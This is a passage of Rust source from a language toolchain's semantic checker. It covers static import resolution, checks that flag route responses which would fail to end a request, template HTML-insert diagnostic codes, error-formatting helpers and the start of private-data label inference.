    /// loader skips profiles too), but the capability-origin gate must
    /// SEE them: a dependency declaring its own `profile capability` is
    /// the self-grant the №954 refusal names.
    pub capability_profiles: Vec<crate::ast::ProfileDecl>,
}

impl ImportModuleGroup {
    /// №954: the flattened skipped-capability-profile list over the
    /// import groups — the argument form `capability::check_imported_
    /// capability_groups` takes. The flattening lives HERE (the semantic
    /// side) so the capability module never names the semantic type:
    /// the capability→semantic edge would fuse the two frozen SCCs into
    /// one cycle (the C4 ratchet), while semantic→capability is the
    /// dependency direction the ownership table owns.
    pub fn flattened_capability_profiles(
        groups: &[ImportModuleGroup],
    ) -> Vec<crate::ast::ProfileDecl> {
        groups
            .iter()
            .flat_map(|g| g.capability_profiles.iter().cloned())
            .collect()
    }
}

/// Наряд №523: statically resolve a program's import tree so the
/// semantic pass sees every symbol the interpreter will have at runtime
/// (the full WHY/mechanics contract lives on `resolve_import_groups`
/// below — this wrapper keeps the №523/№465/№622/№629/conformance
/// callers' signature and feeds the same walk).
pub fn resolve_imports_statically(
    declarations: &[Declaration],
    base_dir: &std::path::Path,
) -> Result<Vec<Declaration>, String> {
    Ok(resolve_import_groups(declarations, base_dir)?.0)
}

/// Наряд №523: statically resolve a program's import tree so the
/// semantic pass sees every symbol the interpreter will have at runtime.
///
/// THE WHY: the historical reason the run path did NOT block on every
/// semantic finding was a false-positive class — "undefined function"
/// on symbols merged from imported modules at runtime (`handle_import`
/// loads `{base_dir}/{path}.mlog` and registers its patterns flat).
/// With the gate resolving the same import tree BEFORE checking, the
/// false-positive class is gone and nothing needs to be exempt.
///
/// MECHANICS (mirror the runtime loader and the bytecode compiler's
/// `resolve_import` — same file-lookup rule `{base_dir}/{path}.mlog`,
/// same recursive sub-import walk, same visited-set on module path):
///
///   * the importing file's declarations WIN over module declarations
///     (runtime parity: imports register first, main registration is
///     last-wins);
///   * name collisions BETWEEN modules are deduplicated first-wins —
///     the runtime treats a flat-merge collision as a warning, so the
///     gate must not invent a "duplicate pattern" error the runtime
///     never raises;
///   * a cycle is skipped via the visited set (no new error class — the
///     runtime loader still rejects circular imports with its own loud
///     error, so net run behavior is unchanged);
///   * `Profile` is skipped (the runtime import loader skips it too).
///
/// The result is the module-side declaration list to be PREPENDED to the
/// program's own declarations before `check_program`. This is a gate
/// helper: it never executes anything, it only parses.
///
/// №897: the run-gate's grouped resolution — the SAME static walk as
/// `resolve_imports_statically` (the №558 one-search rule, the same
/// visited/collision semantics), plus the per-module landing groups.
/// The FIRST tuple element is the module-side declaration list (the
/// same contract the wrapper returns — the caller prepends the entry's
/// own declarations to build the merged check surface, exactly as the
/// №523 gate does), so each group's findings computed under the merged
/// callables surface are byte-identical to its segment of the merged
/// UNCHECKED block.
pub fn resolve_import_groups(
    declarations: &[Declaration],
    base_dir: &std::path::Path,
) -> Result<(Vec<Declaration>, Vec<ImportModuleGroup>), String> {
    // Reserve the importing file's names first — main wins.
    let mut reserved: HashSet<(String, String)> =
        declarations.iter().filter_map(decl_import_ident).collect();
    let mut merged: Vec<Declaration> = Vec::new();
    let mut groups: Vec<ImportModuleGroup> = Vec::new();
    let mut visited: HashSet<String> = HashSet::new();
    collect_import_decls(
        declarations,
        base_dir,
        &mut visited,
        &mut reserved,
        &mut merged,
        &mut groups,
    )?;
    Ok((merged, groups))
}

/// DFS over `Declaration::Import` nodes: parse each module file once
/// (visited-set on the trimmed import path), recurse into sub-imports,
/// and append the module's own declarations (deduplicated) to `out`.
/// Each resolved import records its landing group (№897) AT THE SITE
/// THAT READ THE FILE: the declarations appended by this iteration
/// belong to the module whose source was just read (sub-imports landed
/// in their own groups during the recursion above).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn collect_import_decls(
    declarations: &[Declaration],
    base_dir: &std::path::Path,
    visited: &mut HashSet<String>,
    reserved: &mut HashSet<(String, String)>,
    out: &mut Vec<Declaration>,
    groups: &mut Vec<ImportModuleGroup>,
) -> Result<(), String> {
    for decl in declarations {
        if let Declaration::Import(import) = decl {
            // Parser may include trailing whitespace in `import_path` when
            // the optional `as alias` group is present — the runtime loader
            // trims (modules.rs handle_import); mirror it exactly.
            let module_path = import.path.trim().to_string();
            if !visited.insert(module_path.clone()) {
                continue;
            }
            // №558: the ONE module-search rule (src/module_path.rs) — the
            // same SSOT the runtime loader and the compiler call.
            let file_path = crate::module_path::resolve_module_file(base_dir, &module_path);
            // №475: the import source loader — compile-time, AUTHOR-controlled
            // source text (the same trust domain as the file being checked);
            // the sandbox targets PROGRAM-RUNTIME I/O. The runtime loader
            // (interpreter/modules.rs) and the bytecode compiler's
            // `resolve_import` carry the same justification.
            #[allow(clippy::disallowed_methods)]
            let source = std::fs::read_to_string(&file_path).map_err(|e| {
                format!(
                    "import '{}': cannot read {:?}: {} (the №523 semantic gate resolves imports statically with the same file-lookup rule as the runtime loader)",
                    module_path, file_path, e
                )
            })?;
            let module_decls = crate::parser::parse(&source)
                .map_err(|e| format!("parse error in module '{}': {}", module_path, e))?;
            collect_import_decls(&module_decls, base_dir, visited, reserved, out, groups)?;
            // №897: the landing group of THIS import — the declarations
            // appended by THIS iteration belong to the module whose
            // source was read above (the collision-filtered landing,
            // byte-identical to what reaches the merged surface).
            let mut module_group: Vec<Declaration> = Vec::new();
            let mut module_group_capability: Vec<crate::ast::ProfileDecl> = Vec::new();
            for module_decl in module_decls {
                match &module_decl {
                    // Sub-imports were handled by the recursion above.
                    Declaration::Import(_) => {}
                    // The runtime import loader skips profiles (№325) —
                    // the static merge skips them too; №954: a capability
                    // profile is RECORDED on the group for the origin gate.
                    Declaration::Profile(p) => {
                        if p.name == "capability" {
                            module_group_capability.push(p.clone());
                        }
                    }
                    _ => match decl_import_ident(&module_decl) {
                        // Collision: the runtime flat-merge WARNS, it does not
                        // error — the gate must not invent a duplicate error.
                        Some(key) if reserved.contains(&key) => {}
                        Some(key) => {
                            reserved.insert(key);
                            out.push(module_decl.clone());
                            module_group.push(module_decl);
                        }
                        None => {
                            out.push(module_decl.clone());
                            module_group.push(module_decl);
                        }
                    },
                }
            }
            groups.push(ImportModuleGroup {
                declarations: module_group,
                capability_profiles: module_group_capability,
                source,
            });
        }
    }
    Ok(())
}

/// The (kind-tag, name) pair a declaration is deduplicated by during the
/// static import merge. The kind tag matches `check_program`'s own
/// per-kind duplicate namespaces (pattern / learnable / entity_type /
/// entity / flow / reflex / template / vision / ...): a Pattern and an
/// Entity may legally share a name, two Patterns may not. Unnamed
/// declarations (rules, memorize, hooks, ...) return None and are
/// always included — they carry no duplicate-name error class.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn decl_import_ident(decl: &Declaration) -> Option<(String, String)> {
    let tag: &str;
    let name: String;
    match decl {
        Declaration::Pattern(p) => {
            tag = "pattern";
            name = p.name.clone();
        }
        Declaration::LearnablePattern(lp) => {
            tag = "learnable";
            name = lp.name.clone();
        }
        Declaration::EntityType(e) => {
            tag = "entity_type";
            name = e.name.clone();
        }
        Declaration::EntityRecord(e) => {
            tag = "entity";
            name = e.name.clone();
        }
        Declaration::EntitySimple(e) => {
            tag = "entity";
            name = e.name.clone();
        }
        Declaration::Flow(f) => {
            tag = "flow";
            name = f.name.clone();
        }
        Declaration::Reflex(r) => {
            tag = "reflex";
            name = r.name.clone();
        }
        Declaration::Template(t) => {
            tag = "template";
            name = t.name.clone();
        }
        Declaration::Vision(v) => {
            tag = "vision";
            name = v.name.clone();
        }
        Declaration::Sandbox(s) => {
            tag = "sandbox";
            name = s.name.clone();
        }
        Declaration::Tool(t) => {
            tag = "tool";
            name = t.name.clone();
        }
        _ => return None,
    }
    Some((tag.to_string(), name))
}

/// №581 (the audit d63cc1d X-1): the stable №479 diagnostic code of the
/// respond-terminality advisory. №584 (X-1 step 2) DOWNGRADED the finding
/// from a blocking error to a style WARNING — the VM now compiles bare
/// respond* as terminal in ANY route position (exact TW parity), so the
/// class is closed at the language level; the code survives as the stable
/// machine tag of the advisory (log scrapers, the corpus tooling read the
/// CODE, not the prose).
pub const CODE_RESPOND_NOT_TERMINAL: &str = "RESPOND_NOT_TERMINAL";

/// №600 (the audit 25b375e Y-1, High): the stable №479 diagnostic code of
/// the RESPOND_SWALLOWED refusal — a bare respond* carried by a statement
/// nested under a top-level block-form if/else branch is discarded by the
/// serve lane on BOTH backends (the guard-bypass regression №584 opened);
/// the finding blocks run/serve again and the refusal stamps this code
/// first (the №523 shape), so machine consumers read the CODE.
pub const CODE_RESPOND_SWALLOWED: &str = "RESPOND_SWALLOWED";

/// №673 (gh#1200, В41): the stable №479 diagnostic code of the
/// BREAK_OUTSIDE_LOOP refusal — a break/continue (а) outside any loop
/// (№658-b: the TW refused at runtime, the VM compiled the statement to
/// NOTHING and continued — the audit's import_batch shape: `break` on the
/// error path instead of `return`, and the code after it RAN), or (б)
/// crossing a value-channel boundary — an arm body of a match/if-as-value
/// (№658-a: the TW refused at runtime, the VM silently ABSORBED the signal
/// and ran the loop to its condition). Both are the «молча неверные»
/// class-4 dictionary entries (№653); №673 shifts the refusal to the
/// semantic gate — a loud refusal BEFORE execution on BOTH backends (the
/// check lives in the shared semantic contour, wired into check_program
/// AND compile_program; the runtime mirrors stay untouched as backstops).
/// The gate stamps this code first (the №523 shape).
pub const CODE_BREAK_OUTSIDE_LOOP: &str = "BREAK_OUTSIDE_LOOP";

/// №685 (gh#1252, В44 — the S-1 audit): the stable code of the
/// RAW_INSERT_NOT_HTML gate — a template parameter used in the RAW
/// insert `{{{ param }}}` must be declared `Html`; anything else refuses
/// BEFORE execution on BOTH backends (check_program AND compile_program,
/// the №673 contour shape; the runtime mirrors stay untouched as
/// backstops). The №385/ADR-0169 classification: the code is ADDED,
/// nothing renamed. The gate stamps this code first (the №523 shape).
pub const CODE_RAW_INSERT_NOT_HTML: &str = "RAW_INSERT_NOT_HTML";

/// №695 (gh#1274, В46 — ADR-0188 phase 2): the fail-closed companion of
/// RAW_INSERT_NOT_HTML for the safe stage — the escape-exempt insert
/// `{{ param | safe }}` must be declared `Html`; anything else refuses
/// BEFORE execution on BOTH backends (check_program AND
/// compile_program, the №673 contour shape; the registration refusal
/// stays as the runtime backstop). The №385/ADR-0169 classification:
/// the code is ADDED, nothing renamed. The gate stamps this code first
/// (the №523 shape).
pub const CODE_SAFE_PIPE_NOT_HTML: &str = "SAFE_PIPE_NOT_HTML";

/// №600 (the audit 25b375e Y-1): the SSOT POSITION PREDICATE of the №584
/// early-answer surface — ONE enumeration consumed by BOTH the semantic
/// walk (`check_route_respond_terminality`) and the route-body compiler
/// (`route_body_with_terminal_responds`, which reuses these variants as
/// its recursion mode). The compiler is the REFERENCE enumerator (the TW
/// serve lane is the etalon); the semantic check never invents a second
/// enumeration — every position class below names the exact serve-lane
/// behavior it mirrors:
///
///   * the route body's DIRECT statements answer immediately (the
///     per-statement route walk turns a bare respond* value into the
///     response);
///   * `IfThen` / `Match` / cycle bodies propagate the HttpResponse from
///     ANY depth (eval_block!'s ControlFlow::Return) — cycles answer on
///     the FIRST iteration;
///   * a TOP-LEVEL block-form if/else (`Statement::IfElseBlock`) branch
///     is walked by a PER-STATEMENT loop in server.rs: a DIRECT bare
///     respond* answers, but the value of every NESTED statement is
///     DISCARDED and the branch continues — depth ≥ 2 does NOT stop the
///     route (the compiler's reference comment, compiler.rs).
///
/// The transition table (both consumers walk the SAME transitions):
///   route body → `OnEarlyAnswerSurface`;
///   `OnEarlyAnswerSurface` + IfThen/Match/cycle body →
///     `OnEarlyAnswerSurface` (the lowering descends in full-terminal
///     mode; the bodies propagate from any depth);
///   `OnEarlyAnswerSurface` + IfElseBlock branch → `DirectOnlyBranch`
///     (only the branch's DIRECT bare respond* answers);
///   `DirectOnlyBranch` + any NESTED statement body → `SwallowedNested`
///     (the serve lane discards nested-statement responses; the lowering
///     never descends here — it keeps the pre-№584 shape);
///   `SwallowedNested` + anything → `SwallowedNested`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RespondPosition {
    /// A bare respond* statement HERE answers the route early on BOTH
    /// backends (the №584 lowering rewrites it to `return respond*(...)`):
    /// the route body's direct statements and the IfThen/Match/cycle
    /// bodies at any depth. The finding stays the style advisory
    /// (RESPOND_NOT_TERMINAL, warnings) — the form works, `return
    /// respond(...)` remains the recommended explicit shape.
    OnEarlyAnswerSurface,
    /// The DIRECT-statement surface of a top-level block-form if/else
    /// branch: a DIRECT bare respond* still answers on both backends
    /// (advisory as above), but every statement body NESTED here descends
    /// to `SwallowedNested` — the per-statement branch walk discards
    /// nested-statement values.
    DirectOnlyBranch,
    /// A statement body nested under a top-level block-form if/else branch
    /// (depth ≥ 2): the serve lane discards EVERY response produced here
    /// and the branch continues on BOTH backends — a bare respond* here is
    /// the blocking `RESPOND_SWALLOWED` refusal (№600, fail-closed per the
    /// №581 образец; the migration is one word: `return respond(...)`).
    SwallowedNested,
}

/// №581: the four route-response builtins whose BARE (statement) form owns
/// the early-answer semantics. Exactly the registry
/// set (src/builtins/registry.rs, the "web" family) — a fifth name,
/// `html_response`, lives only in the sink-classification tables and is NOT
/// a registered builtin (a call to it already fails UNDEFINED_FUNCTION).
/// №584: pub(crate) — the ROUTE-BODY compiler reuses the SAME name set for
/// the terminal lowering (one SSOT for "what is a bare respond* call").
pub(crate) const RESPOND_STATEMENT_NAMES: [&str; 4] = [
    "respond",
    "respond_html",
    "respond_html_status",
    "respond_html_doc",
];

/// №581: is this expression a BARE call of one of the RESPOND_STATEMENT_NAMES?
/// Only the direct `name(args)` form counts: a respond* call wrapped in a
/// larger expression (passed as an argument, bound by `let`, compared) does
/// NOT terminate a route on EITHER backend (the value is consumed inline on
/// both) — it is not the X-1 divergence class, and inventing a broader net
/// would manufacture false positives the fail-closed rule forbids.
/// №584: pub(crate) — the route-body compiler reuses this exact predicate
/// for the terminal lowering (a wrapped call stays a plain value there too).
pub(crate) fn bare_respond_call(expr: &Expr) -> bool {
    match expr {
        Expr::FnCall { name, .. } => RESPOND_STATEMENT_NAMES.contains(&name.as_str()),
        // №532 ledger: the parse-only/report tail arm — no security
        // decision reads the non-call variants here (a respond* consumed
        // inside any larger expression terminates nothing on either
        // backend; see the doc comment above).
        Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. }
        | Expr::FieldAccess { .. }
        | Expr::QualifiedCall { .. }
        | Expr::BinaryOp { .. }
        | Expr::IfElse { .. }
        | Expr::List { .. }
        | Expr::IndexAccess { .. }
        | Expr::StructLit { .. }
        | Expr::BlockIfElse { .. }
        | Expr::MatchExpr { .. }
        | Expr::Try { .. }
        | Expr::HandleSource { .. }
        | Expr::ProvBind { .. } => false,
    }
}

/// №581 (the audit d63cc1d X-1) → №584 (X-1 step 2) → №600 (the audit
/// 25b375e Y-1): the respond-terminality walk over route bodies.
///
/// THE HISTORY (why this walk exists): before №584 the VM honored a bare
/// respond* only in the TAIL CHAIN (the route's final statement, or the
/// final statement of an if/match branch that itself ended the route — the
/// №574 branch-tail keep, recursively) and compiled every other position
/// with `Instruction::Pop` — the audit's depth-1 guard shape silently fell
/// through to the protected code while the TW answered immediately. №581
/// closed that window fail-closed (a blocking semantic error); №584 closed
/// the CLASS itself: the route-body compiler (compiler.rs `compile_routes`)
/// now lowers every bare respond* statement to `Call + Return` on the
/// TW early-answer surface — the route body's direct statements, the
/// IfThen/Match/cycle bodies (any depth), and the DIRECT statements of
/// top-level if/else branches. The VM stops at a bare respond* wherever
/// the TW does.
///
/// WHAT REMAINS ADVISORY is a style finding: `return respond(...)` stays
/// the RECOMMENDED form (the explicit early answer — self-documenting
/// control flow, and the shape the entire pre-№584 corpus was migrated
/// to). The advisory carries the stable `RESPOND_NOT_TERMINAL` code as its
/// kind so machine consumers keep reading one tag; it is pushed to
/// `warnings` and NEVER blocks run or serve.
///
/// №600 RESTORED the fail-closed refusal for the ONE form the №584
/// lowering does NOT reach: a bare respond* carried by a statement NESTED
/// under a top-level block-form if/else branch (the serve lane's
/// per-statement branch walk discards nested-statement responses on BOTH
/// backends — the audit's guard `if is_admin(...) == false { respond("403")
/// }` inside another block-if executed the protected DELETE for a
/// non-admin under a style-only warning). №584 retired the №581 error for
/// ALL forms at once, including this non-working one — the protection
/// regression is closed here: the position predicate `RespondPosition`
/// (the SSOT shared with the lowering — the compiler is the reference
/// enumerator) classifies every respond* site, and a `SwallowedNested`
/// site pushes the BLOCKING `RESPOND_SWALLOWED` error into `errors`
/// (with Span and the one-word migration hint). False positives are
/// impossible by construction: the predicate enumerates EXACTLY the
/// positions the lowering rewrites; everything else on the early-answer
/// surface keeps the advisory, and the positions the serve lane discards
/// now refuse loudly.
///
/// The recommended-form walk keeps the terminal-context recursion: a bare
/// respond in the route's tail chain (the №574 shapes) is idiomatic as-is
/// and stays unflagged; everything else (mid-route statements, non-tail
/// branches, cycle bodies) gets the return-form hint once per call site.
fn check_route_respond_terminality(
    stmts: &[Statement],
    terminal_ctx: bool,
    position: RespondPosition,
    route_label: &str,
    warnings: &mut Vec<SpannedError>,
    errors: &mut Vec<SpannedError>,
) {
    let last = stmts.len().checked_sub(1);
    for (i, stmt) in stmts.iter().enumerate() {
        let is_last = Some(i) == last;
        match stmt {
            Statement::ExprStmt { expr, span } => {
                if !bare_respond_call(expr) {
                    continue;
                }
                if position == RespondPosition::SwallowedNested {
                    // №600: the serve lane discards this response on BOTH
                    // backends and the branch continues — the guard-bypass
                    // regression. Fail-closed again (the №581 posture):
                    // a blocking error with Span and the one-word fix.
                    errors.push(
                        SpannedError::at(
                            format!(
                                "respond() nested under a block-form if/else branch does NOT \
                                 stop the route on either backend — write `return respond(...)`; \
                                 ({route_label})"
                            ),
                            span.clone(),
                        )
                        .with_kind(SemanticErrorKind::RespondSwallowed),
                    );
                    continue;
                }
                // On the early-answer surface (direct route-body statements,
                // IfThen/Match/cycle bodies, DIRECT statements of a top-level
                // if/else branch): the form WORKS on both backends — style
                // advisory only, per the tail-chain rules.
                if !(terminal_ctx && is_last) {
                    warnings.push(
                        SpannedError::at(
                            format!(
                                "style: a bare respond* call outside the route tail chain — \
                                 prefer the explicit early-answer form `return respond(...)`; \
                                 ({route_label})"
                            ),
                            span.clone(),
                        )
                        .with_kind(SemanticErrorKind::RespondNotTerminal),
                    );
                }
            }
            Statement::Return { .. } => {
                // The recommended early-answer form on both backends — the
                // respond* call under a `return` is never flagged.
            }
            // IfThen/Match/cycle bodies: from the early-answer surface the
            // bodies stay on it (the lowering descends in full-terminal
            // mode — the bodies propagate the response from any depth);
            // from DirectOnlyBranch or SwallowedNested everything below is
            // swallowed (the serve lane discards nested-statement values).
            Statement::IfThen { body, .. } => {
                check_route_respond_terminality(
                    body,
                    terminal_ctx && is_last,
                    nested_respond_position(position),
                    route_label,
                    warnings,
                    errors,
                );
            }
            Statement::IfElseBlock {
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                // The block-form if/else: a TOP-LEVEL one (entered from the
                // early-answer surface) walks its branches per-statement —
                // only the branch's DIRECT responds answer (DirectOnlyBranch);
                // a NESTED one (already DirectOnlyBranch/SwallowedNested) is
                // itself a discarded nested statement — swallowed below.
                let branch_ctx = terminal_ctx && is_last;
                let branch_position = branch_respond_position(position);
                check_route_respond_terminality(
                    then_body,
                    branch_ctx,
                    branch_position,
                    route_label,
                    warnings,
                    errors,
                );
                for (_, body) in else_ifs {
                    check_route_respond_terminality(
                        body,
                        branch_ctx,
                        branch_position,
                        route_label,
                        warnings,
                        errors,
                    );
                }
                if let Some(eb) = else_body {
                    check_route_respond_terminality(
                        eb,
                        branch_ctx,
                        branch_position,
                        route_label,
                        warnings,
                        errors,
                    );
                }
            }
            Statement::Match {
                arms, else_body, ..
            } => {
                let branch_ctx = terminal_ctx && is_last;
                for arm in arms {
                    check_route_respond_terminality(
                        arm.body(),
                        branch_ctx,
                        nested_respond_position(position),
                        route_label,
                        warnings,
                        errors,
                    );
                }
                if let Some(eb) = else_body {
                    check_route_respond_terminality(
                        eb,
                        branch_ctx,
                        nested_respond_position(position),
                        route_label,
                        warnings,
                        errors,
                    );
                }
            }
            // Cycle bodies: the TW answers on the FIRST iteration (the
            // HttpResponse-as-Return propagation) and the №584 VM lowering
            // (Return inside the compiled loop body) answers on the first
            // iteration too — full parity, advisory severity like anywhere
            // else ON THE SURFACE; swallowed under a block-if branch like
            // every other nested body. A bare respond inside a cycle is
            // unusual style, hence the same return-form hint.
            Statement::While { body, .. }
            | Statement::Each { body, .. }
            | Statement::EachWithIndex { body, .. } => {
                check_route_respond_terminality(
                    body,
                    false,
                    nested_respond_position(position),
                    route_label,
                    warnings,
                    errors,
                );
            }
            // LetBinding/Assign/Memorize/Forget/Relate/Break/Continue
            // carry no statement bodies; a respond* consumed inside
            // their VALUE expressions does not terminate a route on
            // either backend (see bare_respond_call).
            Statement::LetBinding { .. }
            | Statement::Assign { .. }
            | Statement::Break
            | Statement::Continue
            | Statement::Memorize(_)
            | Statement::Forget(_)
            | Statement::Relate(_) => {}
        }
    }
}

/// №600: the statement-body transition of the SSOT position predicate
/// (IfThen/Match/cycle bodies — the surfaces that propagate the response
/// from any depth). From the early-answer surface the bodies stay on it;
/// from a top-level if/else branch (DirectOnlyBranch) or deeper under one
/// (SwallowedNested) everything below is swallowed — the serve lane
/// discards the whole nested statement's value. THE SAME transition the
/// lowering applies when it decides whether to descend (compiler.rs: the
/// non-surface modes keep the pre-№584 shape — no rewrite could make a
/// discarded response answer).
fn nested_respond_position(position: RespondPosition) -> RespondPosition {
    match position {
        RespondPosition::OnEarlyAnswerSurface => RespondPosition::OnEarlyAnswerSurface,
        RespondPosition::DirectOnlyBranch | RespondPosition::SwallowedNested => {
            RespondPosition::SwallowedNested
        }
    }
}

/// №600: the branch-body transition of the SSOT position predicate
/// (Statement::IfElseBlock — the block-form if/else the serve lane walks
/// per-statement). A TOP-LEVEL one (entered from the early-answer surface)
/// puts its branches in DirectOnlyBranch (only the DIRECT bare respond*
/// answers); a nested one is itself a discarded statement — its branches
/// are swallowed. The lowering applies the SAME transition
/// (compiler.rs: OnEarlyAnswerSurface descends the branches in
/// DirectOnlyBranch mode; the other modes keep the pre-№584 shape).
fn branch_respond_position(position: RespondPosition) -> RespondPosition {
    match position {
        RespondPosition::OnEarlyAnswerSurface => RespondPosition::DirectOnlyBranch,
        RespondPosition::DirectOnlyBranch | RespondPosition::SwallowedNested => {
            RespondPosition::SwallowedNested
        }
    }
}

/// №581: the declaration-level entry — every route of every server walks
/// the respond-terminality classification. №584: the surface findings land
/// in `warnings` (advisory); nothing on the early-answer surface blocks
/// run or serve. №600: the swallowed sites (statements nested under a
/// top-level block-form if/else branch) push the BLOCKING
/// RESPOND_SWALLOWED error into `errors` — the fail-closed posture is
/// restored exactly where the serve lane discards responses.
fn check_respond_terminality(
    declarations: &[Declaration],
    warnings: &mut Vec<SpannedError>,
    errors: &mut Vec<SpannedError>,
) {
    for decl in declarations {
        if let Declaration::MlogServer(srv) = decl {
            for r in &srv.routes {
                let label = format!("route {} {}", r.method, r.path);
                check_route_respond_terminality(
                    &r.body,
                    true,
                    RespondPosition::OnEarlyAnswerSurface,
                    &label,
                    warnings,
                    errors,
                );
            }
        }
    }
}

impl SpannedError {
    /// Build a `SpannedError` from a message and an explicit span.
    /// The kind defaults to `Other` (blocking); use `with_kind` at the
    /// construction sites that produce a named kind.
    pub fn at(message: impl Into<String>, span: Span) -> Self {
        Self {
            message: message.into(),
            span,
            kind: SemanticErrorKind::Other,
        }
    }

    /// Наряд №523: attach an explicit structured kind (builder style).
    pub fn with_kind(mut self, kind: SemanticErrorKind) -> Self {
        self.kind = kind;
        self
    }

    /// Build a `SpannedError` from a message and a declaration's span.
    /// Mirrors the legacy `with_line_prefix` shape — but instead of
    /// prefixing the message with the line number, it carries the span
    /// structurally so LSP / programmatic consumers can read it
    /// directly. The message itself stays clean.
    pub fn at_decl(decl: &Declaration, message: impl Into<String>) -> Self {
        Self::at(message, decl.span().clone())
    }

    /// Build a `SpannedError` from a message and an expression's span.
    pub fn at_expr(expr: &Expr, message: impl Into<String>) -> Self {
        Self::at(message, expr.span().clone())
    }

    /// Build a `SpannedError` with no source position. Used for
    /// diagnostics whose originating node is not in the AST (e.g.
    /// audit-category findings that come back with only a line number).
    /// If `line > 0`, the span is constructed to point at that line so
    /// the LSP can still highlight something; otherwise the span is
    /// `Span::unknown()`.
    pub fn at_line(message: impl Into<String>, line: usize) -> Self {
        if line > 0 {
            Self::at(message, Span::new(line as u32, 0, line as u32, 0))
        } else {
            Self::at(message, Span::unknown())
        }
    }
}

/// Result of semantic analysis: errors prevent execution, warnings are advisory.
///
/// Наряд №165: `errors` and `warnings` now carry `SpannedError` (with
/// `Span`) instead of bare `String`. This is an internal breaking
/// change — every caller inside the crate has been updated to access
/// `.message` for display and `.span` for LSP / programmatic use.
#[derive(Debug, Clone, Default)]
pub struct AnalysisResult {
    pub errors: Vec<SpannedError>,
    pub warnings: Vec<SpannedError>,
}

impl AnalysisResult {
    pub fn is_ok(&self) -> bool {
        self.errors.is_empty()
    }

    pub fn error_count(&self) -> usize {
        self.errors.len()
    }

    pub fn warning_count(&self) -> usize {
        self.warnings.len()
    }

    /// Format analysis result for display.
    ///
    /// Preserves the human-readable form previously produced by
    /// `with_line_prefix` (so `mlog check` output stays stable): each
    /// diagnostic is shown as `строка N: <message>` when a span is
    /// present, or just `<message>` when the span is unknown.
    pub fn format(&self) -> String {
        fn render(err: &SpannedError) -> String {
            if err.span.start_line > 0 {
                format!("строка {}: {}", err.span.start_line, err.message)
            } else {
                err.message.clone()
            }
        }
        let mut lines = Vec::new();
        if !self.errors.is_empty() {
            let n = self.errors.len();
            if n == 1 {
                lines.push("1 error:".to_string());
            } else {
                lines.push(format!("{} errors:", n));
            }
            for (i, e) in self.errors.iter().enumerate() {
                lines.push(format!("  {}: {}", i + 1, render(e)));
            }
        }
        if !self.warnings.is_empty() {
            let n = self.warnings.len();
            if n == 1 {
                lines.push("1 warning:".to_string());
            } else {
                lines.push(format!("{} warnings:", n));
            }
            for (i, w) in self.warnings.iter().enumerate() {
                lines.push(format!("  {}: {}", i + 1, render(w)));
            }
        }
        if self.errors.is_empty() && self.warnings.is_empty() {
            lines.push("OK: no issues found.".to_string());
        }
        lines.join("\n")
    }
}

/// Legacy helper preserved for backward compatibility with call sites
/// that already pass `(decl, format!(...))`. Now returns a `SpannedError`
/// instead of a `String` — same ergonomic shape, but carries the span.
fn with_line_prefix(decl: &Declaration, msg: String) -> SpannedError {
    SpannedError::at_decl(decl, msg)
}

/// Valid middleware names for mlogserver blocks.
const VALID_MIDDLEWARE: &[&str] = &["session", "csrf", "security_headers", "rate_limit", "cors"];

/// Valid HTTP methods for route declarations.
const VALID_METHODS: &[&str] = &["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS"];

// ── Statement-level label inference (Наряд №323, ADR-0154 Appendix A) ──
//
// Static propagation of labels `(conf, integrity, consent-scope)` through
// pattern bodies: every statement kind has a contract (input reading,
// output label, side effects, merge rule) recorded in ADR-0154 Appendix A
// and REFERENCE §2.2. Join at merge points is componentwise:
// if/else-if/else branches, match arms, loop exits.
//
// Sources and sanitizers reuse the audit.rs vocabulary (binding_taint),
// projected onto the lattice via `labels::legacy_taint_label` — the bridge
// table of ADR-0154 §5. This is the machinery №325's sink-gate reads.

/// №689 (gh#1256, R-1): the registry private-field bridge — the FIRST
/// flow-path input for the private field marks. Before it, the flow
/// engine was NAME-based only (`label_source`) and the registry
/// field-meta never reached it: the audit's words — «the machine does
/// not check the private → sink flow because there are almost no
/// marks» (R-1: one private row on 526, the mail ПДн all `untrusted`).
///
/// The contract, deliberately NARROW: a registry row whose field-meta
/// section carries `private` seeds the flow layer with the type-layer
/// secret projection — conf=private, integrity=trusted (the ADR-0154 §2
/// form the type-layer `Labeled(String, Private)` carries; the same
/// projection the `env`/`secret` arm uses). Rows without a private
/// mark stay on the old argument-propagation path — the INTEGRITY
/// bridging (untrusted rows) is label_source's kind vocabulary, not
/// this tranche's. The whole-value posture is the fail-closed
/// over-approximation: a struct that contains private data flows as
/// private (`email.uid` inherits the conf the same way
/// `expr_label(FieldAccess)` inherits the object's label); the per-
/// field precision needs the type-aware environment — the stage-2
/// contour. The cure is the existing one: `redact` (the ONLY downward
/// move, ADR-0136/№326). RED-first proof:
/// tests/naryad_689_private_field_flow.rs.
pub(crate) fn registry_private_flow_label(fn_name: &str) -> Option<Label> {
    let spec = crate::builtins::registry::BUILTIN_REGISTRY
        .iter()
        .find(|s| s.name == fn_name)?;
    if spec.field_meta.is_empty() {
        return None;
    }
    let meta = crate::builtins::sig_types::parse_field_meta(spec.field_meta)?;
    let carries_private = meta
        .iter()
        .any(|(_, l)| *l == crate::builtins::sig_types::Label::Private);
    if !carries_private {
        return None;
    }
    Some(Label {
        user: Default::default(),
        conf: crate::labels::Conf::Private,
        integrity: crate::labels::Integrity::Trusted,
        consent: Default::default(),
    })
}

/// Bounded-fixpoint pass cap for `while` bodies. The conf lattice has
/// height 4 (`public < consented < private < poisoned`); monotone joins
/// stabilize any var→var loop-carried chain within that many passes —
/// 8 = height × 2 safety factor. Deterministic, always terminates.
const LABEL_FIXPOINT_MAX_PASSES: usize = 8;

/// Result of the statement-level label inference for one pattern.
#[derive(Debug, Clone)]
pub struct LabelInference {
    /// Final label of every variable bound in the pattern body (params
    /// included), after all merge joins.
    pub var_labels: BTreeMap<String, Label>,
    /// Componentwise join of every `Return` value label and `ExprStmt`
    /// result label — the pattern's output label.
    pub output_label: Label,
}

